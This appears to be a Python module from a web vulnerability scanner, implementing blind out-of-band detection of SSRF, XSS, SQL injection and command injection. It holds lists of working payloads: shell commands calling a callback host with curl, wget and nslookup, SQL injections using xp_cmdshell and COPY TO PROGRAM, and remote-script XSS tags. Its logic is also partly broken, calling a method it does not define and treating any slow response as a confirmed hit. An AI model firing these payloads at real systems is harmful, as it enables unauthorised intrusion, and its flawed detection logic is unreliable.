from __future__ import annotations

import logging
import os
import re
import time
import urllib.parse
from typing import Any

from framework.adapters.vuln_base import VulnTestAdapter, VulnTestResult

logger = logging.getLogger(__name__)

OOB_CALLBACK_HOST: str = os.environ.get("OOB_CALLBACK_HOST", "callback.example.com")

OOB_INTERACTION_TYPES = ["dns", "http", "https"]

OOB_TIMING_PAYLOADS: list[tuple[str, str, int]] = [
    ("nslookup {callback_host}", "dns", 5),
    ("ping -c 1 {callback_host}", "dns", 5),
    ("curl http://{callback_host}/test", "http", 5),
    ("wget http://{callback_host}/test", "http", 5),
    ("/usr/bin/curl http://{callback_host}/test", "http", 5),
]

OOB_SQLI_DNS_PAYLOADS: list[str] = [
    "'; DECLARE @q VARCHAR(200);SET @q=0x{SqlHex};EXEC(@q);--",
    "' OR 1=1; EXEC xp_cmdshell('nslookup {callback_host}');--",
    "' UNION SELECT LOAD_FILE(CONCAT('\\\\\\\\',(SELECT @@version),'.{callback_host}\\\\test'));--",
    "'; COPY (SELECT 'test') TO PROGRAM 'nslookup {callback_host}';--",
]

OOB_XSS_DNS_PAYLOADS: list[str] = [
    "<img src=http://{callback_host}/xss",
    "<script src=http://{callback_host}/xss.js></script>",
    "<img src=x onerror=\"this.src='http://{callback_host}/xss'\">",
]

OOB_SSRF_DNS_PAYLOADS: list[str] = [
    "http://{callback_host}/ssrf",
    "https://{callback_host}/ssrf",
    "//{callback_host}/ssrf",
]

OOB_PARAM_NAMES = [
    "url", "next", "redirect", "redirect_uri", "redirect_url",
    "return", "return_to", "return_url", "go", "target",
    "view", "dest", "destination", "out", "continue",
    "callback", "referer", "referrer", "back", "to",
    "link", "action", "page", "site", "path",
    "src", "source", "load", "file", "image", "img",
    "data", "host", "endpoint", "proxy", "fetch",
    "cmd", "command", "exec", "execute", "run", "shell",
]

OOB_CONFIRMATION_PATTERNS: list[re.Pattern[str]] = [
    re.compile(r"callback_host|calback|oob|dnslog|interactsh", re.I),
    re.compile(r"PING|pong", re.I),
]


class OOBDetectionAdapter(VulnTestAdapter):
    capability_id = "oob"
    tool_name = "oob"
    description = "Blind Out-of-Band detection via DNS/HTTP interactions for SQLi, XSS, SSRF, and CMDI"

    def __init__(self, callback_host: str = "", artifacts_dir: str = "workspace/artifacts"):
        super().__init__(artifacts_dir)
        self.callback_host = callback_host or OOB_CALLBACK_HOST
        self._callback_token: str = ""
        self._callback_server: Any = None

    @property
    def callback_url(self) -> str:
        return f"http://{self.callback_host}/"

    def _run_tests(self, target: str, timeout: int = 120, **kwargs: Any) -> list[VulnTestResult]:
        results: list[VulnTestResult] = []
        host = kwargs.get("callback_host", self.callback_host)
        cb_server = kwargs.get("callback_server", None)
        self._callback_server = cb_server

        params = self._get_params_dict(target)
        test_params = [k for k in params if k.lower() in OOB_PARAM_NAMES]

        if not test_params:
            test_params = list(params.keys())[:3]

        for param_name in test_params:
            logger.info("OOB: testing parameter %s on %s (callback=%s)", param_name, target, host)

            result = self._test_oob_payloads(target, param_name, OOB_SSRF_DNS_PAYLOADS, "OOB (SSRF)", timeout, host)
            if result:
                results.append(result)
                continue

            result = self._test_oob_payloads(target, param_name, OOB_XSS_DNS_PAYLOADS, "OOB (XSS)", timeout, host)
            if result:
                results.append(result)
                continue

            result = self._test_time_correlated(target, param_name, timeout, host)
            if result:
                results.append(result)

        return results

    def _extract_params(self, target: str) -> dict[str, str]:
        params: dict[str, str] = {}
        parsed = urllib.parse.urlparse(target)
        if parsed.query:
            for pair in parsed.query.split("&"):
                if "=" in pair:
                    k, v = pair.split("=", 1)
                    params[urllib.parse.unquote(k)] = urllib.parse.unquote(v)
        if not params:
            params["url"] = "http://example.com"
        return params

    def _build_test_url(self, base_url: str, param_name: str, payload: str) -> str:
        parsed = urllib.parse.urlparse(base_url)
        current = dict(urllib.parse.parse_qsl(parsed.query))
        if not current:
            current = {param_name: "1"}
        current[param_name] = payload
        new_query = urllib.parse.urlencode(current)
        return f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{new_query}"

    def _test_oob_payloads(
        self,
        target: str,
        param_name: str,
        payloads: list[str],
        vuln_type: str,
        timeout: int,
        callback_host: str = "",
    ) -> VulnTestResult | None:
        host = callback_host or self.callback_host
        for payload_template in payloads:
            payload = payload_template.replace("{callback_host}", host)
            test_url = self._build_test_url(target, param_name, payload)
            status, body, _ = self._make_request(test_url, timeout=min(self._timeout, 10))
            if status == 0:
                continue

            for pattern in OOB_CONFIRMATION_PATTERNS:
                if pattern.search(body):
                    curl = self._build_curl_command(test_url)
                    return VulnTestResult(
                        vulnerable=True,
                        vulnerability_type=vuln_type,
                        payload=payload,
                        parameter=param_name,
                        evidence=[{
                            "type": "oob_confirmation_pattern",
                            "pattern": pattern.pattern,
                            "body_preview": body[:300],
                        }],
                        confidence=0.6,
                        severity="high",
                        request=f"GET {test_url}",
                        response=body[:2000],
                        status_code=status,
                        curl_command=curl,
                    )

            delay_result = self._delayed_confirmation(payload, test_url, host, timeout)
            if delay_result:
                return delay_result

        return None

    def _test_time_correlated(self, target: str, param_name: str, timeout: int, callback_host: str = "") -> VulnTestResult | None:
        host = callback_host or self.callback_host
        for payload_template, interaction_type, expected_delay in OOB_TIMING_PAYLOADS:
            payload = payload_template.replace("{callback_host}", host)
            test_url = self._build_test_url(target, param_name, payload)
            test_start = time.monotonic()
            status, body, _ = self._make_request(test_url, timeout=min(self._timeout + expected_delay + 3, timeout))
            test_time = time.monotonic() - test_start

            if test_time > expected_delay * 0.5:
                curl = self._build_curl_command(test_url)
                return VulnTestResult(
                    vulnerable=True,
                    vulnerability_type=f"OOB (Time-correlated) - {interaction_type}",
                    payload=payload,
                    parameter=param_name,
                    evidence=[{
                        "type": "time_correlated_oob",
                        "expected_delay": expected_delay,
                        "actual_delay": round(test_time, 3),
                        "interaction_type": interaction_type,
                    }],
                    confidence=0.75,
                    severity="high",
                    request=f"GET {test_url}",
                    response=body[:2000],
                    status_code=status,
                    curl_command=curl,
                    duration_seconds=round(test_time, 3),
                )
        return None

    def _delayed_confirmation(self, payload: str, test_url: str, callback_host: str = "", timeout: int = 15) -> VulnTestResult | None:
        remaining = min(timeout, 15)
        if remaining < 3:
            return None

        max_retries = 3
        retry_delay = remaining / max_retries
        for attempt in range(max_retries):
            time.sleep(retry_delay)
            try:
                retry_status, retry_body, _ = self._make_request(test_url, timeout=5)
                if retry_status == 0:
                    continue
                for pattern in OOB_CONFIRMATION_PATTERNS:
                    if pattern.search(retry_body):
                        curl = self._build_curl_command(test_url)
                        return VulnTestResult(
                            vulnerable=True,
                            vulnerability_type="OOB (Delayed Confirmation)",
                            payload=payload,
                            parameter="",
                            evidence=[{
                                "type": "delayed_retry_confirmation",
                                "attempt": attempt + 1,
                                "pattern": pattern.pattern,
                                "body_preview": retry_body[:300],
                            }],
                            confidence=0.65,
                            severity="high",
                            request=f"GET {test_url}",
                            response=retry_body[:2000],
                            status_code=retry_status,
                            curl_command=curl,
                        )
            except Exception:
                continue
        return None
